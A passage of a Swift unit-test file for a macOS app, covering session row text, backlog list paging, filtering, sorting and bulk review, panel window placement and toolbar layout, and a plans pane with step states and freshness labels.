        runner.expect(text.contains("graph 9 \u{B7} reads 14 (1.6\u{D7})"), "graph and reads")
        runner.expect(text.contains("skills 1/2 used"), "skills")
        runner.expect(text.contains("not run: ponytail"), "which skill did not run")
        runner.expect(text.contains("$4.21"), "cost")
        runner.expect(text.contains("21 commits") && text.contains("behind by 2"), "commits and behind")
        runner.expect(text.contains("4/5 steps"), "plan")
        runner.expect(text.contains("53 files"), "diff")
        runner.expect(text.contains("Finish the gate"), "the backlog item it holds")
        runner.expect(text.contains("own branch marvin/tab/fix-the-thing"), "own branch")
        runner.expect(!text.contains("isolated"), "one word per concept")
        runner.expect(text.contains("2f7d3e37-456b"), "the id stays reachable")
        let unsure = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"a","state":"idle","worktree":{"slug":"s","branch":"b","state":"session","commits":2,"dirty":false,"mergeNote":"It may be merged already."}}]}"#.utf8))?.first?.worktree
        runner.expect(SessionRowText.details(.idle, entry { $0.worktree = unsure }, now: at(1), name: "n", claim: nil, supervisorEnabled: false)
            .contains("It may be merged already."), "what the engine cannot say about the merge")
        let notOpen = SessionRowText.details(.waiting, SessionEntry(id: "abc"), now: at(1), name: "abc", claim: nil, supervisorEnabled: false, isOpenTab: false)
        runner.expect(notOpen.contains("Not open as a tab. Open it to read the conversation."), "a session with no tab says so on its card")
        let bare = SessionRowText.details(.idle, SessionEntry(id: "abc"), now: at(1), name: "abc", claim: nil, supervisorEnabled: false)
        runner.expect(bare, equals: ["abc", "abc", "shared checkout"], "a session with nothing known prints only what is known")
    }
}

// MARK: - Backlog window and plans panel (pane standard, 25.11.2026)

// The Resolved tab is paged (ADR-0044 addendum, 27.11.2026): the open items and
// the counts come when the window opens, the archive a page at a time.
runner.suite("backlog-resolved-paging") {
    func row(_ id: String, _ status: String) -> BacklogItem {
        BacklogItem(id: id, title: id, body: "", status: status, severity: "med", created: "2026-11-01")
    }

    runner.test("a fresh read of the open items keeps the resolved rows already in hand, and drops one the server now lists as open") {
        let current = [row("a", "open"), row("r1", "done"), row("r2", "dismissed"), row("back", "done")]
        let merged = BacklogPaging.mergeOpen([row("a", "open"), row("b", "provisional"), row("back", "open")], into: current)
        runner.expect(merged.map(\.id), equals: ["a", "b", "back", "r1", "r2"], "open rows first, resolved rows kept, a reopened row is the open one")
        runner.expect(merged.first { $0.id == "back" }?.status, equals: "open", "the server's row wins")
    }

    runner.test("a page of the archive is appended, replaces a row it repeats, and a reset starts the resolved list over") {
        let current = [row("a", "open"), row("r1", "done"), row("r2", "done")]
        let next = BacklogPaging.mergePage([row("r2", "done"), row("r3", "dismissed")], into: current, reset: false)
        runner.expect(next.map(\.id), equals: ["a", "r1", "r2", "r3"], "no duplicate, page order kept")
        let again = BacklogPaging.mergePage([row("r9", "done")], into: current, reset: true)
        runner.expect(again.map(\.id), equals: ["a", "r9"], "reset drops the old resolved rows, keeps the open ones")
    }

    runner.test("the footer says how much is loaded, and disappears when everything is") {
        runner.expect((BacklogPaging.footer(loaded: 100, total: 2544) ?? "").contains("Showing 100 of 2544"), "partial load")
        runner.expect(BacklogPaging.footer(loaded: 2544, total: 2544) == nil, "complete load")
        runner.expect(BacklogPaging.pageSize, equals: 100, "a hundred at a time")
    }
}

runner.suite("backlog-browse-pane-standard") {
    let now = ISO8601DateFormatter().date(from: "2026-11-25T12:00:00Z")!
    func item(_ id: String, _ title: String, status: String = "open", severity: String = "med",
              created: String = "2026-11-20", kind: String? = nil, blocked: Bool? = nil, blockedOn: String? = nil,
              body: String = "", claimedBy: String? = nil, claimedBranch: String? = nil) -> BacklogItem {
        BacklogItem(id: id, title: title, body: body, status: status, severity: severity, created: created,
                    kind: kind, blocked: blocked, blockedOn: blockedOn, claimedBy: claimedBy, claimedBranch: claimedBranch)
    }
    let items = [
        item("a", "Fix retry jitter", severity: "high", created: "2026-11-24", kind: "bug"),
        item("b", "Document the groom review", severity: "low", created: "2026-10-01", kind: "docs"),
        item("c", "Rotate the signing key", severity: "high", created: "2026-09-01", blocked: true, blockedOn: "accountant sign-off"),
        item("d", "Auto-captured: flaky cache test", status: "provisional", severity: "med", created: "2026-11-25"),
        item("e", "Auto-captured: dead config key", status: "provisional", severity: "low", created: "2026-11-25"),
        item("f", "Shipped thing", status: "done", severity: "med", created: "2026-08-01"),
        item("g", "In flight", status: "doing", severity: "med", created: "2026-11-10", claimedBy: "1a2b3c4daaaa", claimedBranch: "marvin/tab/fix-the-thing"),
    ]

    runner.test("scopes split the list by status and count it") {
        let c = BacklogBrowse.counts(items)
        runner.expect(c.open, equals: 4, "open + doing")
        runner.expect(c.review, equals: 2, "provisional")
        runner.expect(c.resolved, equals: 1, "done + dismissed")
        let open = BacklogBrowse.filter(items, BacklogFilter(scope: .open))
        runner.expect(open.map(\.id), equals: ["a", "b", "c", "g"], "open scope keeps open and doing, in input order")
        runner.expect(BacklogBrowse.filter(items, BacklogFilter(scope: .review)).map(\.id), equals: ["d", "e"], "review scope is the provisional items")
    }

    runner.test("search needs every word, ignores case, and looks in body, kind and id") {
        let with = items + [item("h", "Unrelated", body: "mentions the Signing Key rotation")]
        runner.expect(BacklogBrowse.filter(with, BacklogFilter(query: "signing")).map(\.id), equals: ["c", "h"], "title and body")
        runner.expect(BacklogBrowse.filter(with, BacklogFilter(query: "SIGNING key rotate")).map(\.id), equals: ["c"], "every word, any case")
        runner.expect(BacklogBrowse.filter(with, BacklogFilter(query: "bug")).map(\.id), equals: ["a"], "kind is searchable")
        runner.expect(BacklogBrowse.filter(with, BacklogFilter(query: "   ")).count, equals: 5, "blank query matches all")
        runner.expect(BacklogBrowse.filter(with, BacklogFilter(query: "nothing like this")).isEmpty, "no match is empty")
    }

    runner.test("severity, kind and blocked filters narrow, and are counted") {
        var f = BacklogFilter()
        runner.expect(f.activeFilterCount, equals: 0, "default filter narrows nothing")
        f.severities = ["high"]
        runner.expect(BacklogBrowse.filter(items, f).map(\.id), equals: ["a", "c"], "high only")
        runner.expect(f.activeFilterCount, equals: 1, "counted")
        f.blocked = .hide
        runner.expect(BacklogBrowse.filter(items, f).map(\.id), equals: ["a"], "hide blocked")
        f.blocked = .only
        f.severities = ["high", "med", "low"]
        runner.expect(BacklogBrowse.filter(items, f).map(\.id), equals: ["c"], "only blocked")
        f.blocked = .all
        f.hiddenKinds = ["bug", "docs"]
        runner.expect(BacklogBrowse.filter(items, f).map(\.id), equals: ["c", "g"], "hidden kinds drop out, unclassified stays")
        f.onlyIds = ["g"]
        runner.expect(BacklogBrowse.filter(items, f).map(\.id), equals: ["g"], "flagged-only narrows")
        runner.expect(f.activeFilterCount, equals: 2, "kinds and flagged both counted")
        runner.expect(f.isNarrowed, "a filter narrows")
        runner.expect(!BacklogFilter(scope: .resolved).isNarrowed, "a scope alone is not a narrowing")
        runner.expect(BacklogFilter(query: "x").isNarrowed, "a search narrows")
    }

    runner.test("sorting is by severity then newest, or by age, or by title, and is stable") {
        let open = BacklogBrowse.filter(items, BacklogFilter(scope: .open))
        runner.expect(BacklogBrowse.sort(open, by: .severity).map(\.id), equals: ["a", "c", "g", "b"], "severity, newest first within a band")
        runner.expect(BacklogBrowse.sort(open, by: .newest).map(\.id), equals: ["a", "g", "b", "c"], "newest")
        runner.expect(BacklogBrowse.sort(open, by: .oldest).map(\.id), equals: ["c", "b", "g", "a"], "oldest")
        runner.expect(BacklogBrowse.sort(open, by: .title).map(\.id), equals: ["b", "a", "g", "c"], "title")
        let ties = [item("z", "Same", created: "2026-11-01"), item("y", "Same", created: "2026-11-01")]
        runner.expect(BacklogBrowse.sort(ties, by: .oldest).map(\.id), equals: ["y", "z"], "equal keys fall back to the id")
    }

    runner.test("groups carry a title and a count, empty bands vanish, order is fixed") {
        let open = BacklogBrowse.sort(BacklogBrowse.filter(items, BacklogFilter(scope: .open)), by: .severity)
        let bySeverity = BacklogBrowse.sections(open, group: .severity, now: now)
        runner.expect(bySeverity.map(\.title), equals: ["High", "Medium", "Low"], "severity bands in rank order")
        runner.expect(bySeverity.map { $0.items.count }, equals: [2, 1, 1], "counts")
        let byKind = BacklogBrowse.sections(open, group: .kind, now: now)
        runner.expect(byKind.map(\.title), equals: ["Bug", "Docs", "Unclassified"], "kind order, unclassified last")
        let byStatus = BacklogBrowse.sections(open, group: .status, now: now)
        runner.expect(byStatus.map(\.title), equals: ["In progress", "Open"], "status bands")
        let byAge = BacklogBrowse.sections(open, group: .age, now: now)
        runner.expect(byAge.map(\.title), equals: ["Added this week", "Added this month", "Older"], "age bands")
        runner.expect(byAge.map { $0.items.map(\.id) }, equals: [["a"], ["g"], ["c", "b"]], "age membership")
        let none = BacklogBrowse.sections(open, group: .none, now: now)
        runner.expect(none.count, equals: 1, "one untitled band")
        runner.expect(none[0].title, equals: "", "untitled")
        runner.expect(BacklogBrowse.sections([], group: .severity, now: now).isEmpty, "nothing to band")
        runner.expect(BacklogBrowse.sections([], group: .none, now: now).isEmpty, "nothing, no empty band")
    }

    runner.test("a row's second line leads with where the item stands, then severity, kind and age") {
        runner.expect(BacklogRowText.secondary(items[0], now: now), equals: "High · bug · 1d", "a plain open item says nothing about status")
        runner.expect(BacklogRowText.secondary(items[2], now: now), equals: "Blocked · waits on accountant sign-off · High · 2mo", "blocked leads, with its reason; no kind, nothing invented")
        runner.expect(BacklogRowText.secondary(item("x", "x", blocked: true), now: now), equals: "Blocked · Medium · 5d", "blocked without a reason says so")
        runner.expect(BacklogRowText.secondary(items[6], now: now), equals: "In progress · tab: fix-the-thing · Medium · 2w", "who holds it")
        runner.expect(BacklogRowText.secondary(item("y", "y", status: "doing", blocked: true, blockedOn: "a review", claimedBy: "1a2b3c4daaaa"), now: now),
                      equals: "In progress · session 1a2b3c4d · Blocked · waits on a review · Medium · 5d", "doing and blocked say both")
        runner.expect(BacklogRowText.secondary(items[3], now: now), equals: "Auto-captured · Medium · today", "provisional")
        runner.expect(BacklogRowText.secondary(items[5], now: now), equals: "Done · Medium · 3mo", "resolved")
        runner.expect(BacklogRowText.secondary(item("w", "w", created: "garbage"), now: now), equals: "Medium", "an unreadable date is left out")
    }

    runner.test("age is as short as a line allows") {
        func age(_ d: String) -> String? { BacklogAge.label(created: d, now: now) }
        runner.expect(age("2026-11-25"), equals: "today", "same day")
        runner.expect(age("2026-11-24"), equals: "1d", "a day")
        runner.expect(age("2026-11-11"), equals: "2w", "two weeks")
        runner.expect(age("2026-09-25"), equals: "2mo", "two months")
        runner.expect(age("2024-01-01"), equals: "2y", "two years")
        runner.expect(age("2026-11-25T10:00:00.000Z"), equals: "today", "a full timestamp reads too")
        runner.expect(age("2027-01-01"), equals: "today", "a future date is not negative")
        runner.expect(age("") == nil, "empty is unknown")
    }

    runner.test("each status offers exactly one visible action and the rest in the menu") {
        let prov = BacklogRowActions.forStatus("provisional")
        runner.expect(prov.primary, equals: .keep, "a capture is kept or not")
        runner.expect(prov.menu, equals: [.dismiss], "dismiss is away from keep")
        let open = BacklogRowActions.forStatus("open")
        runner.expect(open.primary, equals: .plan, "open work is planned")
        runner.expect(open.menu, equals: [.done, .export, .dismiss], "the rest")
        runner.expect(BacklogRowActions.forStatus("doing").primary, equals: .done, "work in flight is finished")
        runner.expect(BacklogRowActions.forStatus("done").primary, equals: .reopen, "a resolved item reopens")
        runner.expect(BacklogRowActions.forStatus("dismissed").menu.isEmpty, "nothing else on a resolved row")
        runner.expect(BacklogAction.dismiss.isDestructive, "dismiss is the destructive one")
        runner.expect(!BacklogAction.done.isDestructive, "done is not")
        runner.expect(BacklogAction.keep.targetStatus, equals: "open", "keep opens it")
        runner.expect(BacklogAction.dismiss.targetStatus, equals: "dismissed", "dismiss dismisses")
        runner.expect(BacklogAction.plan.targetStatus == nil, "planning is not a status change here")
    }

    runner.test("a bulk review names its count, and only ever touches captures") {
        let shown = BacklogBrowse.filter(items, BacklogFilter(scope: .review))
        let all = BacklogBulk.targets(selected: [], shown: shown)
        runner.expect(all.items.map(\.id), equals: ["d", "e"], "nothing selected: every capture shown")
        runner.expect(!all.fromSelection, "not from a selection")
        runner.expect(BacklogBulk.buttonTitle(.keep, all), equals: "Keep all 2…", "the count is on the button")
        runner.expect(BacklogBulk.confirmTitle(.dismiss, all), equals: "Dismiss all 2 auto-captured items?", "and in the question")
        let one = BacklogBulk.targets(selected: ["d"], shown: shown)
        runner.expect(one.items.count, equals: 2, "a single selected item is not a bulk subject")
        let sel = BacklogBulk.targets(selected: ["d", "e", "a"], shown: shown + [items[0]])
        runner.expect(sel.items.map(\.id), equals: ["d", "e"], "a non-capture in the selection is ignored")
        runner.expect(sel.fromSelection, "two captures selected: the selection is the subject")
        runner.expect(BacklogBulk.buttonTitle(.dismiss, sel), equals: "Dismiss 2 selected…", "selected wording")
        runner.expect(BacklogBulk.confirmTitle(.keep, sel), equals: "Keep the 2 selected auto-captured items?", "selected question")
        runner.expect(BacklogBulk.targets(selected: ["a", "b"], shown: [items[0], items[1]]).items.isEmpty, "open items are never a bulk target")
        runner.expect(BacklogBulk.Kind.keep.status, equals: "open", "keep opens")
        runner.expect(BacklogBulk.Kind.dismiss.status, equals: "dismissed", "dismiss dismisses")
    }

    runner.test("a body splits into description, dated notes and links") {
        let body = """
        The capped delay synchronises clients. See https://example.com/issue/12.

        > note 2026-11-10 — waiting on the retry design
        > dismissed — superseded by the new client
        > a free line

        <!-- marvin:links -->
        **Related:** [ADR-0044](docs/decisions/0044.md) · [[backlog-groom]]
        """
        let p = BacklogBody.parse(body)
        runner.expect(p.text, equals: "The capped delay synchronises clients. See https://example.com/issue/12.", "description without notes or trailer")
        runner.expect(p.notes.count, equals: 3, "three notes")
        runner.expect(p.notes[0], equals: BacklogNote(date: "2026-11-10", label: "note", text: "waiting on the retry design"), "dated note")
        runner.expect(p.notes[1], equals: BacklogNote(date: nil, label: "dismissed", text: "superseded by the new client"), "resolution note")
        runner.expect(p.notes[2], equals: BacklogNote(date: nil, label: "note", text: "a free line"), "free note")
        runner.expect(p.links.map(\.target), equals: ["docs/decisions/0044.md", "backlog-groom", "https://example.com/issue/12"], "related links first, then bare urls, trailing dot dropped")
        runner.expect(p.links[0].label, equals: "ADR-0044", "link label")
        runner.expect(BacklogBody.parse("").text, equals: "", "empty body")
        runner.expect(BacklogBody.parse("One.\n\n\n\n> note x\n\n\nTwo.").text, equals: "One.\n\nTwo.", "the gaps notes leave behind are closed")
    }

    runner.test("folded groups are remembered, and the default can be folded too") {
        var d = BrowseDisclosure(raw: "")
        runner.expect(!d.isCollapsed("high"), "open by default")
        d.toggle("high")
        runner.expect(d.isCollapsed("high"), "folded")
        runner.expect(BrowseDisclosure(raw: d.raw).isCollapsed("high"), "survives a string round trip")
        d.toggle("high")
        runner.expect(d.raw, equals: "", "back to default stores nothing")
        runner.expect(d.isCollapsed("older", defaultCollapsed: true), "folded by default")
        d.toggle("older", defaultCollapsed: true)
        runner.expect(!d.isCollapsed("older", defaultCollapsed: true), "opened")
        runner.expect(!BrowseDisclosure(raw: d.raw).isCollapsed("older", defaultCollapsed: true), "an opened default-folded group stays open")
        d.prune(keeping: ["high"])
        runner.expect(d.raw, equals: "", "choices about vanished groups are dropped")
    }
}

runner.suite("panel-windows") {
    let screen = CGRect(x: 0, y: 25, width: 1440, height: 875)
    let second = CGRect(x: 1440, y: 0, width: 1920, height: 1055)
    let main = CGRect(x: 200, y: 100, width: 1100, height: 700)
    let ideal = CGSize(width: 1080, height: 720), least = CGSize(width: 480, height: 428)
    func open(_ saved: String?, _ screens: [CGRect] = [screen, second], over: CGRect? = main) -> CGRect {
        PanelFrame.opening(saved: saved, screens: screens, over: over, ideal: ideal, least: least)
    }

    runner.test("a window opens where it was left, at the size it had") {
        let left = CGRect(x: 1500, y: 120, width: 940, height: 700)
        runner.expect(open(PanelFrame.encode(left)), equals: left, "on the second screen too")
    }

    runner.test("a window left on a screen that is gone comes back whole") {
        let back = open("1500,120,940,700", [screen])
        runner.expect(screen.contains(back), "on the screen: \(back)")
        runner.expect(back.size, equals: CGSize(width: 940, height: 700), "with its size")
        runner.expect(back.midX, equals: main.midX, "at the main window")
    }

    runner.test("a window that hangs over the edge or is too big is moved back") {
        runner.expect(open("1300,-300,940,700", [screen]), equals: CGRect(x: 500, y: 25, width: 940, height: 700), "moved, not shrunk")
        runner.expect(open("0,0,3000,2000", [screen]), equals: screen, "shrunk to the screen")
        runner.expect(open("300,300,250,180", [screen]).size, equals: least, "the size of an earlier version, under the minimum")
    }

    runner.test("the first time: a size for the screen, centred on the main window") {
        runner.expect(open(nil), equals: CGRect(x: 210, y: 90, width: 1080, height: 720), "centred")
        let small = CGRect(x: 0, y: 0, width: 1000, height: 640)
        let first = open(nil, [small], over: nil)
        runner.expect(first, equals: CGRect(x: 50, y: 32, width: 900, height: 576), "nine tenths of a small screen")
        runner.expect(open("garbage"), equals: open(nil), "a memory that says nothing is none")
        runner.expect(open("940,700"), equals: open(nil), "nor does the size of an earlier version")
        runner.expect(screen.contains(open(nil, over: CGRect(x: 1000, y: 25, width: 440, height: 300))), "never over the edge")
    }

    runner.test("a screen smaller than the minimum keeps the title bar") {
        let tiny = CGRect(x: 0, y: 0, width: 400, height: 300)
        let f = open(nil, [tiny], over: nil)
        runner.expect(f.size, equals: least, "the minimum holds")
        runner.expect(f.maxY == tiny.maxY && f.minX == tiny.minX, "top left on the screen: \(f)")
    }

    runner.test("a frame under the minimum grows down and to the right") {
        runner.expect(PanelFrame.held(CGRect(x: 10, y: 500, width: 200, height: 200), least: least),
                      equals: CGRect(x: 10, y: 272, width: 480, height: 428), "the top left corner stays")
        let was = CGRect(x: 100, y: 100, width: 600, height: 500)
        runner.expect(PanelFrame.held(CGRect(x: 500, y: 100, width: 200, height: 500), least: least, from: was),
                      equals: CGRect(x: 220, y: 100, width: 480, height: 500), "the left edge is dragged: the right one stays")
        runner.expect(PanelFrame.held(CGRect(x: 100, y: 100, width: 200, height: 500), least: least, from: was),
                      equals: CGRect(x: 100, y: 100, width: 480, height: 500), "the right edge is dragged: the left one stays")
        runner.expect(PanelFrame.held(CGRect(x: 100, y: 100, width: 600, height: 50), least: least, from: was),
                      equals: CGRect(x: 100, y: 100, width: 600, height: 428), "the top edge is dragged: the bottom one stays")
        runner.expect(PanelFrame.held(CGRect(x: 100, y: 550, width: 600, height: 50), least: least, from: was),
                      equals: CGRect(x: 100, y: 172, width: 600, height: 428), "the bottom edge is dragged: the top one stays")
        runner.expect(PanelFrame.held(main, least: least), equals: main, "a bigger one is left alone")
    }

    runner.test("list and detail stand side by side when both keep their minimum") {
        typealias L = BacklogWindowLayout
        let shown = [480, 640, 641, 720, 940, 1400].map { L.isSplit(width: $0) }
        runner.expect(shown, equals: [false, false, true, true, true, true], "one column up to 640")
        for width in stride(from: 641.0, through: 2400, by: 7) {
            for chosen in [0.0, 300, 380, 700, 5000] {
                let list = L.listWidth(chosen: chosen, width: width)
                guard list >= L.leastList, width - list - L.divider >= L.leastDetail else {
                    return runner.expect(false, "list \(list) of \(width)")
                }
            }
        }
        runner.expect(L.listWidth(chosen: 380, width: 1400), equals: 380, "a growing window gives its room to the detail")
        runner.expect(L.listWidth(chosen: 600, width: 720), equals: 379, "less room, less list")
        runner.expect(L.listWidth(chosen: 600, width: 1400), equals: 600, "and the choice is back with the room")
    }

    runner.test("a step of a resize that changes nothing is the same arrangement") {
        typealias L = BacklogWindowLayout
        let parts = L.ToolbarParts(scopes: 260, scopeMenu: 110, named: [65, 70, 72, 74], icons: [34, 34, 40, 34], filterIcon: 40, moreIcon: 34)
        func at(_ width: Double) -> L.Arrangement { L.Arrangement(width: width, parts, chosenList: 380) }
        runner.expect(at(1000), equals: at(1400), "wide")
        runner.expect(at(480), equals: at(540), "narrow")
        runner.expect(at(700) != at(690), "the list gives way below 721")
        runner.expect(at(640).split, equals: false, "one column")
    }

    runner.test("the toolbar gives up names, then icons, then the row of scopes") {
        typealias L = BacklogWindowLayout
        func parts(scopes: Double) -> L.ToolbarParts {
            L.ToolbarParts(scopes: scopes, scopeMenu: scopes / 2.4, named: [65, 70, 72, 74], icons: [34, 34, 40, 34], filterIcon: 40, moreIcon: 34)
        }
        let usual = parts(scopes: 260)
        let steps = [1400, 940, 720, 600, 480].map { L.toolbar(width: $0, usual) }
        runner.expect(steps, equals: [.names, .names, .icons, .more, .menu], "at the usual counts")
        let long = parts(scopes: 340)
        runner.expect([1400, 940, 720, 600, 480].map { L.toolbar(width: $0, long) }, equals: [.names, .names, .icons, .menu, .menu], "five-digit counts step down earlier")
        let widths = L.Toolbar.allCases.map { L.needed($0, usual) }
        runner.expect(widths, equals: widths.sorted(by: >), "every step needs less than the one before")
        runner.expect(L.needed(.menu, long) <= L.least.width, "the last step fits in the smallest window")
        runner.expect(L.toolbar(width: 100, usual), equals: .menu, "nothing under the last step")
    }
}

runner.suite("backlog-selection-click") {
    let order = ["a", "b", "c", "d", "e"]
    func click(_ how: BacklogSelectionClick, _ now: Set<String>, _ id: String) -> Set<String> { how.applied(to: now, id, in: order) }
    runner.test("a click takes an item, Command adds one, Shift takes a run") {
        runner.expect(click(.replace, ["a", "b"], "c"), equals: ["c"], "a plain click takes one")
        runner.expect(click(.toggle, ["a"], "c"), equals: ["a", "c"], "Command adds")
        runner.expect(click(.toggle, ["a", "c"], "c"), equals: ["a"], "and takes away")
        runner.expect(click(.extend, ["b"], "d"), equals: ["b", "c", "d"], "Shift goes down to it")
        runner.expect(click(.extend, ["d"], "b"), equals: ["b", "c", "d"], "and up")
        runner.expect(click(.extend, ["a", "d"], "b"), equals: ["a", "b"], "from the first one, when it lies between")
        runner.expect(click(.extend, [], "c"), equals: ["c"], "nothing to go from")
        runner.expect(click(.extend, ["gone"], "c"), equals: ["c"], "nor from one that is not shown")
        runner.expect(click(.extend, ["a"], "gone"), equals: ["gone"], "one that is not in the order is taken alone")
    }
}

runner.suite("backlog-browse-cache") {
    func item(_ id: String, _ severity: String, _ status: String = "open") -> BacklogItem {
        let json = "{\"id\":\"\(id)\",\"title\":\"\(id)\",\"body\":\"\",\"status\":\"\(status)\",\"severity\":\"\(severity)\",\"created\":\"2026-11-14\"}"
        return try! JSONDecoder().decode(BacklogItem.self, from: Data(json.utf8))
    }
    runner.test("it sorts again only when something in the list can have changed") {
        let cache = BacklogBrowseCache()
        let now = Date(timeIntervalSince1970: 1_800_000_000)
        var items = [item("a", "low"), item("b", "high"), item("c", "med", "doing")]
        func view(_ f: BacklogFilter = BacklogFilter(), _ s: BacklogSort = .severity, _ g: BacklogGroup = .severity, at: Date = now) -> [BacklogSection] {
            cache.view(items, filter: f, sort: s, group: g, now: at)
        }
        for _ in 0..<5 { runner.expect(view(), equals: BacklogBrowse.view(items, filter: BacklogFilter(), sort: .severity, group: .severity, now: now), "the same answer") }
        runner.expect(cache.sorted, equals: 1, "asked five times, sorted once")
        _ = view(BacklogFilter(query: "b")); _ = view(BacklogFilter(), .severity, .none); _ = view(at: now.addingTimeInterval(3600))
        runner.expect(cache.sorted, equals: 4, "a search, a group, an hour later")
        items[0] = item("a", "high")
        runner.expect(view().flatMap(\.items).filter { $0.severity == "high" }.count, equals: 2, "a changed item is in its new place")
        for _ in 0..<2 {
            runner.expect(cache.statusCounts(items, BacklogFilter()), equals: BacklogBrowse.statusCounts(items, BacklogFilter()), "the counts of the filter menu")
        }
    }
}

runner.suite("windows of the checks") {
    runner.test("AppKit cannot move them onto a display") {
        let app = EngineSource.root.appendingPathComponent("macos")
        let sources = BacklogCountSourceScan.loadSources(macosDir: app.path)
        runner.expect(sources.count > 100, "the sources are read")
        let plain = sources.filter { $0.value.range(of: #"[=(,]\s*NSWindow\("#, options: .regularExpression) != nil }.keys.sorted()
        runner.expect(plain, equals: [], "a check opens a CheckWindow, not an NSWindow")
        let starts = ["LiveCheck", "SurfaceSnapshot", "MarkdownSnapshot", "TodoStripSnapshot"].filter {
            sources[$0 + ".swift"]?.contains("CheckWindows.keepOffDisplays") != true
        }
        runner.expect(starts, equals: [], "every start that checks or draws ends itself rather than show a window")
    }
}

runner.suite("plans-pane-standard") {
    let now = ISO8601DateFormatter().date(from: "2026-11-25T12:00:00Z")!
    func ago(_ minutes: Double) -> Date { now.addingTimeInterval(-minutes * 60) }
    func plan(_ id: String, _ title: String, done: Int, of total: Int) -> Plan {
        let steps = (1...max(total, 1)).map { PlanStep(content: "Step \($0) of \(title)", status: $0 <= done ? "completed" : "pending") }
        return Plan(id: id, title: title, text: "", path: nil, steps: total == 0 ? [] : steps)
    }

    runner.test("a step state has its own glyph and its own word, so colour is never the only cue") {
        let states = ["pending", "in_progress", "completed", TodoItem.superseded].map(PlanStepState.init(status:))
        runner.expect(states, equals: [.pending, .inProgress, .completed, .superseded], "mapping")
        runner.expect(Set(states.map(\.glyph)).count, equals: 4, "four different glyphs")
        runner.expect(Set(states.map(\.word)).count, equals: 4, "four different words")
        runner.expect(PlanStepState.superseded.word, equals: "Superseded", "superseded reads as superseded")
        runner.expect(PlanStepState.superseded.glyph != PlanStepState.completed.glyph, "never the tick of a done step")
        runner.expect(PlanStepState(status: "something else"), equals: .pending, "unknown reads as pending")
        runner.expect(PlanStepState.superseded.isClosed && PlanStepState.completed.isClosed, "both are out of the way")
        runner.expect(!PlanStepState.superseded.countsAsDone, "superseded is not done")
    }

    runner.test("progress is done over total, and a sub-step count leaves out superseded ones") {
        runner.expect(PlanProgressText.text(done: 3, total: 12), equals: "3 / 12", "done / total")
        runner.expect(PlanProgressText.fraction(done: 3, total: 12), equals: 0.25, "bar fill")
        runner.expect(PlanProgressText.fraction(done: 0, total: 0), equals: 0, "no steps, no divide")
        let step = PlanStep(content: "x", status: "in_progress", subtasks: [
            TodoItem(content: "a", status: "completed", activeForm: nil),
            TodoItem(content: "b", status: "pending", activeForm: nil),
            TodoItem(content: "c", status: TodoItem.superseded, activeForm: nil),
        ])
        let sub = PlanProgressText.sub(step)
        runner.expect(sub.done == 1 && sub.total == 2 && sub.superseded == 1, "1 of 2, one superseded set aside")
    }

    runner.test("a long step shows its lead and keeps the whole text one click away") {
        let long = "**Wire the gate.** The gate reads the diff the commit seals and refuses a boundary path without both reviews, then logs the refusal for the practice loop."
        runner.expect(PlanStepDisplay.lead(long), equals: "Wire the gate.", "the bold lead")
        runner.expect(PlanStepDisplay.hasMore(long), "the rest can be expanded")
        runner.expect(!PlanStepDisplay.hasMore("Add the retry test"), "a short step has nothing to expand")
        runner.expect(!PlanStepDisplay.hasMore("**Add the retry test**"), "emphasis alone is not 'more'")
        runner.expect(PlanStepDisplay.full(long), equals: "Wire the gate. The gate reads the diff the commit seals and refuses a boundary path without both reviews, then logs the refusal for the practice loop.", "emphasis markers are dropped from the full text")
    }

    runner.test("a plan says how fresh it is, and flags one that has gone quiet") {
        runner.expect(PlanFreshness.label(updated: ago(0.2), now: now), equals: "updated just now", "seconds")
        runner.expect(PlanFreshness.label(updated: ago(12), now: now), equals: "updated 12m ago", "minutes")
        runner.expect(PlanFreshness.label(updated: ago(180), now: now), equals: "updated 3h ago", "hours")
        runner.expect(PlanFreshness.label(updated: ago(60 * 50), now: now), equals: "updated 2d ago", "days")
        runner.expect(PlanFreshness.label(updated: nil, now: now) == nil, "no date, no claim")
        runner.expect(PlanFreshness.isStale(updated: ago(45), complete: false, now: now), "an unfinished plan quiet for 45 minutes is stale")
        runner.expect(!PlanFreshness.isStale(updated: ago(12), complete: false, now: now), "12 minutes is not")
        runner.expect(!PlanFreshness.isStale(updated: ago(60 * 40), complete: true, now: now), "a finished plan is never stale")
        runner.expect(!PlanFreshness.isStale(updated: nil, complete: false, now: now), "unknown is not flagged")
    }

    runner.test("past plans are grouped active, recent, older, newest first") {
        let plans = [
            plan("old1", "Old finished", done: 4, of: 4),
            plan("act", "Retry backoff", done: 3, of: 12),
            plan("rec1", "Recent finished", done: 2, of: 2),
            plan("rec2", "Recent unfinished", done: 1, of: 5),
            plan("nodate-open", "No date, unfinished", done: 0, of: 3),
            plan("nodate-done", "No date, finished", done: 3, of: 3),
        ]
        let dates: [String: Date] = ["old1": ago(60 * 24 * 20), "act": ago(3), "rec1": ago(60 * 24 * 2), "rec2": ago(60 * 5)]
        let s = PlanBrowse.sections(plans, activeId: "act", updated: { dates[$0.id] }, now: now, query: "")
        runner.expect(s.map(\.kind), equals: [.active, .recent, .older], "three groups")
        runner.expect(s[0].plans.map(\.id), equals: ["act"], "the active plan is alone in its group")
        runner.expect(s[1].plans.map(\.id), equals: ["rec2", "rec1", "nodate-open"], "recent, newest first, undated unfinished last")
        runner.expect(s[2].plans.map(\.id), equals: ["old1", "nodate-done"], "older, undated finished last")
        runner.expect(PlanGroupKind.older.title, equals: "Older", "title")
        runner.expect(PlanGroupKind.older.startsCollapsed && !PlanGroupKind.active.startsCollapsed && !PlanGroupKind.recent.startsCollapsed, "only older starts folded")
    }

    runner.test("a search narrows by title or step text, and an empty group vanishes") {
        let plans = [plan("a", "Retry backoff", done: 1, of: 3), plan("b", "Cache layer", done: 0, of: 2)]
        let s = PlanBrowse.sections(plans, activeId: nil, updated: { _ in nil }, now: now, query: "cache")
        runner.expect(s.flatMap { $0.plans.map(\.id) }, equals: ["b"], "title match")
        runner.expect(PlanBrowse.sections(plans, activeId: nil, updated: { _ in nil }, now: now, query: "step 2 of retry").flatMap { $0.plans.map(\.id) }, equals: ["a"], "a step's text matches")
        runner.expect(PlanBrowse.sections(plans, activeId: nil, updated: { _ in nil }, now: now, query: "zzz").isEmpty, "nothing matches, nothing shows")
        runner.expect(PlanBrowse.sections([], activeId: nil, updated: { _ in nil }, now: now, query: "").isEmpty, "no plans")
    }

    runner.test("a finished plan is one line; an unfinished one shows its steps; the active one always does") {
        runner.expect(PlanBrowse.startsExpanded(plan("a", "A", done: 2, of: 2), isActive: false) == false, "finished and not active: folded")
